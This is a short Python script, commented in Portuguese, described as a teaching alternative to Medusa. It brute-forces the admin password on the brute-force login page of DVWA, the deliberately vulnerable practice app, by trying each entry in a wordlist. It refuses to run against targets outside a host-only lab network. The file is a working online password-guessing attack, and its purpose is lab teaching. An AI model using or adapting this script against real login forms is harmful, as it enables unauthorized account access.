#!/usr/bin/env python3
"""
Alternativa didática ao Medusa para o formulário de Brute Force do DVWA.
Mostra, de forma transparente, o que a ferramenta faz por baixo dos panos.

Uso:
    python3 dvwa_bruteforce.py 192.168.56.101 <PHPSESSID> ../wordlists/passwords.txt
Somente para uso no laboratório (rede host-only 192.168.56.0/24).
"""
import sys
import requests

LAB_PREFIX = "192.168.56."
FAIL_TEXT = "Username and/or password incorrect"


def main():
    if len(sys.argv) != 4:
        sys.exit(__doc__)
    target, sessid, wordlist = sys.argv[1:]
    if not target.startswith(LAB_PREFIX):
        sys.exit(f"[!] {target} fora da rede do laboratório. Abortando.")

    url = f"http://{target}/dvwa/vulnerabilities/brute/"
    cookies = {"PHPSESSID": sessid, "security": "low"}

    with open(wordlist, encoding="utf-8") as f:
        senhas = [linha.strip() for linha in f if linha.strip()]

    for i, senha in enumerate(senhas, 1):
        params = {"username": "admin", "password": senha, "Login": "Login"}
        r = requests.get(url, params=params, cookies=cookies, timeout=5)
        if "login.php" in r.url:
            sys.exit("[!] Sessão expirada: faça login de novo e atualize o PHPSESSID.")
        if FAIL_TEXT not in r.text:
            print(f"[+] Senha encontrada após {i} tentativas: admin:{senha}")
            return
        print(f"[-] {i:>3} admin:{senha}")
    print("[-] Nenhuma senha da lista funcionou.")


if __name__ == "__main__":
    main()
